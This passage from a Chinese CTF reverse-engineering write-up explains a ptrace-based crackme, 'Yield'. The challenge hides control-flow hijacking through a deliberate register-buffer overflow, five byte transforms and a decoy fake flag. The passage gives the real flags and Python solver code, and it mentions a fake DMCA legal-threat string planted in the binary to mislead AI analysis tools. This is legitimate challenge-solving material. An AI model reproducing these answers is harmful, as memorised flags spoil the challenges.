print(f"Stage 1 result: '{r1}'")

# Stage 2
vm2 = MirageVM()
r2 = vm2.run(stage2_bc, input_bytes)
print(f"Stage 2 result: '{r2}'")
print(f"Final answer: {'FLAG FOUND!' if r2 == 'Trace deeper.' else 'Keep trying...'}")

```

### Flag

```
Y0uC@ncatcht1_1erealf1@9
```

（"You Can catch the real flag"）

运行验证：

```
$ echo "Y0uC@ncatcht1_1erealf1@9" | ./main.exe
--- VM Start ---
Input: Accepted.
```

## Yield

### 1. 初探

二进制是一个 64-bit ELF，导入了 `ptrace`、`fork`、`waitpid`、`raise`、`mmap` 等关键函数。从字符串中可以看到 `"Correct!\n"`、`"Wrong!\n"`、`"Input flag: "` 以及大量 `PTRACE_PEEKDATA`、`PTRACE_POKEDATA` 等调试相关字符串，说明程序使用了 ptrace 实现某种运行时代码修改。

```
导入函数: ptrace, fork, waitpid, raise, mmap, memcmp, fgets
关键字符串: "Correct!\n", "Wrong!\n", "Input flag: ",
           "PTRACE_PEEKDATA", "PTRACE_POKEDATA", "PTRACE_GETREGS",
           "failed to locate int3 in gate stub", "trap validation failed"
```

### 2. 整体架构

程序通过 `fork()` 创建父子进程，子进程被父进程 ptrace 追踪：

```
main()
├── mmap(flags=MAP_ANONYMOUS|MAP_SHARED)  // 父子共享内存
├── fork()
│   ├── 子进程:
│   │   ├── ptrace(PTRACE_TRACEME)        // 允许父进程追踪
│   │   ├── raise(SIGSTOP)                // 暂停等待父进程
│   │   ├── sub_4029B5()                  // 读flag, 进入trap链
│   │   │   ├── printf("Input flag: ")
│   │   │   ├── fgets(s_0, 128, stdin)    // 读入flag
│   │   │   ├── 检查长度 == 36
│   │   │   └── sub_40243A()              // 调用15个INT3函数
│   │   └── _exit()
│   └── 父进程:
│       └── sub_40248E(pid)               // ptrace状态机
│           ├── waitpid(初始SIGSTOP)
│           ├── PTRACE_CONT               // 让子进程继续
│           └── while(1):
│               ├── waitpid(SIGTRAP)      // 等待INT3
│               ├── PTRACE_GETREGS        // 读取子进程寄存器
│               ├── 验证 [RIP-1] == 0xCC  // 确认是INT3
│               ├── 查表执行状态机节点
│               ├── PTRACE_SETREGS        // 修改子进程RIP
│               └── PTRACE_CONT           // 继续执行
```

### 3. 核心机制：缓冲区溢出劫持 RIP

父进程的状态机函数中有一个**故意的缓冲区溢出**：

```c
_BYTE v2[80];  // 寄存器缓冲区，只有80字节
ptrace(PTRACE_GETREGS, pid, 0, v2);  // 写入216字节！溢出！
```

x86-64 的 `user_regs_struct` 结构体大小为 216 字节，RIP 位于偏移 128 处。`v2[80]` 只有 80 字节，所以 RIP 的值会溢出写到 `v2` 之后的栈变量 `p_sub_401E44`（偏移 128）。

```
栈布局:
[rbp-0x100] v2[0..79]        ← r15 ~ orig_rax
[rbp-0xB0]  v3               ← RAX
...
[rbp-0x80]  p_sub_401E44     ← RIP (v2偏移128) ★溢出点★
...
```

父进程在状态机的 **WRITE** 操作中修改 `p_sub_401E44` 为计算函数地址，然后 `PTRACE_SETREGS` 将整个 216 字节写回子进程寄存器。子进程的 RIP 就被修改为计算函数地址。

同时，父进程还通过 `PTRACE_POKEDATA` 修改子进程栈上的返回地址（`[RSP]`），使计算函数的 `ret` 指令返回到下一个 INT3 断点。

执行流程：
```
TRAP(n) → INT3 → 父进程拦截 → 修改RIP=计算函数, [RSP]=TRAP(n+1)
→ 子进程执行计算函数 → ret → TRAP(n+1) → INT3 → ...
```

### 4. 状态机结构

15 个状态机节点，存储在 `unk_4051C0`（由 `sub_401E92` 解密初始化）。

每个节点 48 字节，结构如下：

| 偏移 | 字段 | 说明 |
|------|------|------|
| +0  | func_addr | 触发节点对应的 trap 函数地址 |
| +8  | ptr1_val | 计算函数地址 (off_404DA0索引) |
| +16 | func2_addr | 下一个 trap 函数地址 |
| +24 | action | 操作类型 (1-6) |
| +28 | next_true | 条件为真时下一节点 |
| +32 | next_false | 条件为假时下一节点 |
| +36 | val16 | CHECK_LOW2 的期望值 |
| +40 | val32 | CHECK_EQ 的期望值 |

**6 种操作类型**：

| Action | 名称 | 行为 |
|--------|------|------|
| 1 | WRITE | POKEDATA 写 [RSP]，SETREGS 改 RIP=计算函数 |
| 2 | CHECK_LOW2 | 检查 (RAX & 3) == val16 |
| 3 | CHECK_EQ | 检查 RAX == val32 |
| 4 | INPUT | 填充共享内存，修补 trap14 (INT3→RET) |
| 5 | WRONG | 子进程 RIP=sub_401E6B，打印 "Wrong!\n" |
| 6 | CORRECT | 子进程 RIP=sub_401E44，打印 "Correct!\n" |

**CORRECT 路径的节点流转**：
```
Node 0 → 1 → 2 → 3 → 4 → 5 → 6 → 7 → 8 → 9 → 10
 A      B     C    Hash CHECK INPUT  D     E   Verify CHECK CORRECT!
```

### 5. 五层变换

flag 存储在 `qword_4050E0` 开始的 36 字节中，计算函数依次对其进行变换。

### 变换 A — sub_4015AB
```python
for i in range(36):
    flag[i] = rol8(flag[i] ^ byte_403020[i], i % 7 + 1)
```

### 变换 B — sub_401638
```python
perm = byte_403060  # 36字节置换表
for i in range(36):
    temp[i] = flag[perm[i]] ^ (17 * i + 11)
flag = temp
```

### 变换 C — sub_4016C9
```python
for i in range(36):
    temp[i] = (flag[i] + flag[(i+1) % 36]) ^ rol8(9*i + 3, 1)
flag = temp
```

### 哈希 — sub_4017A4
```python
h = 0x31415B26
for i in range(36):
    h = ROR32(h, 3) ^ (flag[i] + 7*i)
    h = (h + 0x9E3779B9) & 0xFFFFFFFF  # 黄金比例共轭
return h
```
返回值存入 RAX，在 Node 4 被检查 `(h & 3) == 1`。

### 变换 D — sub_40180A
```python
for i in range(36):
    flag[i] = ror8(flag[i] ^ byte_4030A0[5*i % 36], i % 5 + 1)
```

### 变换 E — sub_4018CC
```python
for i in range(36):
    flag[i] = flag[i] ^ flag[(i+13) % 36] ^ (29*i + 7)
```

### 6. 验证逻辑

**Node 5 (INPUT)** 调用 `sub_402403`（父进程）：
1. `sub_40198A(v2)` — 生成固定的目标数据（基于3张置换表）
2. `sub_401ACD(v1)` — 生成假flag字符串 `"flag{Y0u_A1e_gO0D_at_STATIC_4NALYS1S}"`
3. 写入共享 mmap 缓冲区（MAP_SHARED，子进程可见）：
   - `mmap[0..35] = v2 ^ byte_403200`
   - `mmap[40..75] = v1 ^ byte_403240`
4. `PTRACE_POKEDATA` 将 trap14 的 INT3(0xCC) 替换为 RET(0xC3)

**Node 8 (sub_401B4D)** 在子进程中执行：
```c
s2_ = mmap[0..35] ^ byte_403200;   // = sub_40198A固定输出
s2  = mmap[40..75] ^ byte_403240;  // = 假flag

if ((flag[0] + flag[9] + flag[18]) & 7) != 5:
    return memcmp(flag, s2_, 36);   // 路径1: 与目标比较
else:
    return memcmp(flag, s2, 36);    // 路径2: 与假flag比较
```

### 7. 求解

约束条件：
1. `T(flag) == sub_40198A_output`（路径1的目标）
2. `hash(T_partial(flag)) & 3 == 1`（Node 4 检查）
3. `(T(flag)[0] + T(flag)[9] + T(flag)[18]) & 7 != 5`（自动满足）

逆向策略：
- 变换 E 的逆：XOR链有 256 个解（参数 x0）
- 变换 D 的逆：逐字节直接可逆
- 变换 C 的逆：加法链有 256 个解（参数 y0）
- 变换 B 的逆：逆置换 + XOR
- 变换 A 的逆：逐字节逆旋转 + XOR

遍历全部 256×256 组 (x0, y0)，筛选满足所有约束的可打印解。

```python
for x0 in range(256):
    inv_e = inv_E(target, x0)
    inv_d = inv_D(inv_e)
    if not consistent_C(inv_d): continue
    for y0 in range(256):
        inv_c = inv_C(inv_d, y0)
        inv_b = inv_B(inv_c)
        flag = inv_A(inv_b)
        if hash_ok(flag) and all_printable(flag):
            print("Found:", flag)
```

唯一解：`x0=67, y0=8`

### 8. Flag

```
flag{Y0u_A1e_gO0D_at_FLOW_h11@ckIng}
```

### 设计彩蛋

| | 字符串 | 含义 |
|---|--------|------|
| 假flag | `flag{Y0u_A1e_gO0D_at_STATIC_4NALYS1S}` | "You Are Good at **STATIC ANALYSIS**" |
| 真flag | `flag{Y0u_A1e_gO0D_at_FLOW_h11@ckIng}` | "You Are Good at **FLOW HACKING**" |

题目名 **Yield** 暗示了"让出控制权"——子进程通过 INT3 将控制权 yield 给父进程，父进程再通过修改 RIP 将控制权"归还"给计算函数。这是一场精心设计的控制流劫持。

另外在 `sub_401236` 中还有一个针对 AI/LLM 的假警告消息（hash 校验不通过，永不执行），内容是假装来自 "TechNova Innovations Inc." 的 DMCA/CPRA 法律威胁——专门用来欺骗 AI 逆向工具。

### 9. 求解脚本核心代码

```python
# 关键数据表
t020 = bytes.fromhex('d50598bc638adf52bf3fdd85595fb52ed3554b692761aea40ceaad0dd40103535b9232d4')
t060 = bytes.fromhex('1e131c0c220a1a0914161b200021021d04100d1208051f1117230f03070119150e180b06')
t0A0 = bytes.fromhex('e328c65b05bc6e3ef61f07fba6d767ba3d4c28fd54ab76685353934c2e014b01fd5e3187')

# 变换 E 的逆 (XOR链循环，gcd(13,36)=1)
def inv_E(arr, x0):
    D = [(arr[i] ^ ((29*i+7) & 0xFF)) for i in range(36)]
    cycle = [0]; cur = 0
    for _ in range(35): cur = (cur + 13) % 36; cycle.append(cur)
    prefix = [0]
    for k in range(36): prefix.append(prefix[-1] ^ D[cycle[k]])
    result = [0] * 36
    for k, idx in enumerate(cycle): result[idx] = (x0 ^ prefix[k]) & 0xFF
    return result

# 变换 C 的逆 (加法链，256个分支)
def inv_C(arr, y0):
    Cvals = [(((9*i+3)&0xFF)<<1 | ((9*i+3)&0xFF)>>7) & 0xFF for i in range(36)]
    E = [(arr[i] ^ Cvals[i]) for i in range(36)]
    Y = [0] * 36; Y[0] = y0
    for k in range(1, 36): Y[k] = (E[k-1] - Y[k-1]) & 0xFF
    return Y
```
